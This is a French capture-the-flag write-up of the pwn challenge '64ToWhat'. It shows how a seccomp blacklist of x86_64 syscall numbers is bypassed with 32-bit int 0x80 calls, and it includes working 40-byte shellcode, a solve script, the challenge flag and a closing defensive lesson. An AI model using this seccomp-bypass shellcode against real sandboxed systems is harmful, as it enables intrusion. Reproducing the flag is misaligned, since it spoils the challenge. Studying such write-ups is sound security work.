# 64ToWhat — Pwn (docker)

- **ID :** 90
- **Catégorie :** pwn
- **Type :** docker (500 pts, instance à lancer via l'API)
- **Hôte obtenu :** `imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443` (TLS, `conn_type: tcp`)
- **Fichiers fournis :** `dist.zip` (`main.c`, binaire `chall`)
- **Flag :** `shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}`

## 1. Contexte et énoncé

> One shellcode to rule them all.
> The flag is in `flag.txt`.

Le programme lit 40 octets de shellcode, installe un filtre **seccomp**, puis
saute dans notre code. Le but est de lire `flag.txt` alors que les appels
système classiques sont interdits.

L'instance Docker se lance via l'API :

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":90}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=90'
```

La réponse indique `host`, `port: 443`, `conn_type: tcp`. Le port 443 est en
réalité exposé en TLS (comme souvent sur cette plateforme) : on se connecte
avec `ncat --ssl-verify <host> 443` ou avec pwntools `remote(host, 443,
ssl=True)`.

## 2. Analyse de la source

```c
#define CODE    0x40404000
#define PAGE    0x1000
#define SC_SIZE 0x28

unsigned char *code = mmap((void *)CODE, PAGE, PROT_READ | PROT_WRITE | PROT_EXEC,
                           MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
printf("Shellcode: ");
if (read(0, code, SC_SIZE) <= 0) exit(1);

sandbox();
((void (*)(void))code)();
```

- On dispose d'une page RWX à l'adresse fixe `0x40404000`.
- On peut envoyer au plus `0x28` = **40 octets** de shellcode.
- Ensuite le filtre seccomp s'applique avant de sauter dans la page.

### Le filtre seccomp

```c
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
    BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),   /* no x32 ABI */
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    DENY(0), DENY(17), DENY(19), DENY(295), ... // read, pread64, readv, ...
    DENY(2), DENY(257), DENY(437), ...          // open, openat, openat2, ...
    DENY(59), DENY(322), ...                    // execve, execveat
    DENY(56), DENY(435), DENY(57), DENY(58), ... // clone, fork, vfork
    DENY(101), DENY(157), DENY(158), ...        // ptrace, prctl, arch_prctl
    ...
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
};
```

Le macro `DENY(n)` génère :

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, nr, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS)
```

Donc si le numéro de syscall vaut `nr`, on saute sur `KILL_PROCESS` ;
sinon on saute la ligne suivante et on continue. Le filtre :

1. charge `seccomp_data.nr` ;
2. tue si `nr >= 0x40000000` (blocage de l'ABI x32 qui utilise ce bit) ;
3. tue pour une liste de numéros x86_64 (read=0, open=2, execve=59, etc.) ;
4. autorise tout le reste (`SECCOMP_RET_ALLOW`).

**Le point faible :** le filtre ne vérifie jamais `seccomp_data.arch` et ne
liste que des numéros de l'ABI **x86_64**.

## 3. L'astuce : passer par l'ABI 32 bits avec `int 0x80`

Depuis un processus 64 bits, l'instruction `int 0x80` déclenche l'ancien
mécanisme d'appel système **i386 32 bits**. Le noyau utilise alors la table
des numéros 32 bits, et `seccomp_data.nr` contient ce numéro 32 bits.

Or les numéros 32 bits diffèrent des numéros 64 bits :

| Appel voulu | Numéro x86_64 (bloqué ?) | Numéro i386 (`int 0x80`) |
|-------------|--------------------------|--------------------------|
| `open`      | 2 (bloqué)               | **5** (autorisé : c'est `fstat` en 64 bits) |
| `read`      | 0 (bloqué)               | **3** (autorisé : `close` en 64 bits) |
| `write`     | 1 (autorisé)             | **4** (autorisé : `stat` en 64 bits) |
| `sendfile`  | 40 (autorisé)            | **187** (autorisé) |

Le check `nr >= 0x40000000` ne pose pas de problème (5, 3, 187 sont petits)
et aucun de ces numéros n'apparaît dans la liste `DENY(...)`. On peut donc
ouvrir et lire le fichier via `int 0x80`.

### Contrainte des pointeurs 32 bits

En ABI i386, les arguments sont des registres 32 bits (`ebx`, `ecx`, `edx`,
`esi`). Les adresses de la pile (`0x7fff...`) ou de la libc ne tiennent pas
dans 32 bits. Heureusement, notre page de code est à `0x40404000`, une
adresse 32 bits valide et accessible en lecture/écriture/exécution ! On peut
y placer :

- la chaîne `"flag.txt"` à l'offset 32, soit `0x40404020` ;
- le buffer de sortie inutile si on utilise `sendfile` (qui écrit
  directement du fd du fichier vers stdout).

## 4. Construire 40 octets de shellcode

Le budget est de 40 octets pile, chaîne comprise. On place le code sur 32
octets puis `"flag.txt"` sur 8 octets à l'offset 32. La page étant
`mmap`ée anonyme (remplie de zéros), l'octet juste après nos 40 octets vaut
déjà `0` : la chaîne est donc bien terminée par un NUL sans avoir à l'envoyer.

```asm
; --- open("flag.txt", O_RDONLY) via i386 ---
push 5
pop  rax              ; eax = 5 (SYS_open i386)
mov  ebx, 0x40404020  ; pointeur vers "flag.txt"
xor  ecx, ecx         ; flags = O_RDONLY
xor  edx, edx         ; mode = 0
int  0x80             ; eax = fd

; --- sendfile(1, fd, NULL, 0x100) via i386 ---
mov  ecx, eax         ; ecx = fd d'entrée
push 1
pop  rbx              ; ebx = 1 (stdout)
xor  edx, edx         ; offset = NULL (utilise la position du fichier)
mov  esi, 0x100       ; count = 256 octets
xor  eax, eax
mov  al, 0xbb         ; eax = 187 (SYS_sendfile i386)
int  0x80

; --- données à l'offset 32 (0x40404020) ---
db "flag.txt"
```

Détail des tailles :

| Instruction                          | Octets |
|--------------------------------------|--------|
| `push 5; pop rax`                    | 3      |
| `mov ebx, 0x40404020`                | 5      |
| `xor ecx, ecx`                       | 2      |
| `xor edx, edx`                       | 2      |
| `int 0x80`                           | 2      |
| `mov ecx, eax`                       | 2      |
| `push 1; pop rbx`                    | 3      |
| `xor edx, edx`                       | 2      |
| `mov esi, 0x100`                     | 5      |
| `xor eax, eax; mov al, 0xbb`         | 4      |
| `int 0x80`                           | 2      |
| **Total code**                       | **32** |
| `"flag.txt"`                         | 8      |
| **Total**                            | **40** |

Après le `sendfile`, l'exécution continue dans les octets de `"flag.txt"` et
le programme plante (SIGSEGV), mais ce n'est pas grave : `stdout` est non
bufferisé (`setvbuf(stdout, NULL, _IONBF, 0)`) et le flag a déjà été envoyé.

## 5. Exploit et exécution

Le script final est dans `challenges/pwn/64towhat/solve.py` :

```python
sc  = b'\x6a\x05\x58'                 # push 5; pop rax
sc += b'\xbb\x20\x40\x40\x40'         # mov ebx, 0x40404020
sc += b'\x31\xc9'                     # xor ecx, ecx
sc += b'\x31\xd2'                     # xor edx, edx
sc += b'\xcd\x80'                     # int 0x80 (open)
sc += b'\x89\xc1'                     # mov ecx, eax
sc += b'\x6a\x01\x5b'                 # push 1; pop rbx
sc += b'\x31\xd2'                     # xor edx, edx
sc += b'\xbe\x00\x01\x00\x00'         # mov esi, 0x100
sc += b'\x31\xc0\xb0\xbb'             # xor eax,eax; mov al,0xbb
sc += b'\xcd\x80'                     # int 0x80 (sendfile)
sc += b'flag.txt'
assert len(sc) == 40
```

Test local avec un `flag.txt` factice :

```text
$ python3 solve.py local
Shellcode: shellmates{LOCAL_64}
```

Test contre l'instance Docker (TLS sur le port 443) :

```text
$ python3 solve.py imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443 tls
...
Shellcode: shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

## 6. Erreurs classiques et leçons

- **Écrire du shellcode 64 bits classique** (`syscall` avec `rax=2` pour
  `open`) : il est tué immédiatement par le filtre (`SECCOMP_RET_KILL_PROCESS`).
- **Mettre `"flag.txt"` sur la pile** : en `int 0x80`, le pointeur est
  tronqué à 32 bits, or la pile est vers `0x7fff...` → adresse invalide. Il
  faut placer la chaîne dans la page de code à `0x40404000`.
- **Oublier le NUL final** : ici la page mmap est zéro-initialisée, donc
  l'octet à l'offset 40 est déjà 0. Si on envoyait moins de 40 octets ou si
  la chaîne n'était pas à la fin, il faudrait l'inclure.
- **Dépasser 40 octets** : `read(0, code, 0x28)` ne lit que 40 octets ; le
  shellcode doit tenir exactement dans ce budget (d'où l'utilisation de
  `sendfile` plus compact que `read` + `write`, et de `push imm8; pop` pour
  charger les petits numéros).
- **Oublier TLS** : `conn_type: tcp` avec le port 443 signifie en pratique
  TLS ; sans `--ssl-verify` / `ssl=True`, on ne reçoit rien d'exploitable.
- **Leçon sécurité** : un filtre seccomp doit vérifier `seccomp_data.arch`
  et bloquer l'ABI 32 bits (`int 0x80`) s'il ne veut autoriser que du 64 bits,
  ou utiliser une liste blanche plutôt qu'une liste noire. Ici la liste noire
  des numéros x86_64 est contournée par les numéros i386.

Flag final :

```text
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```
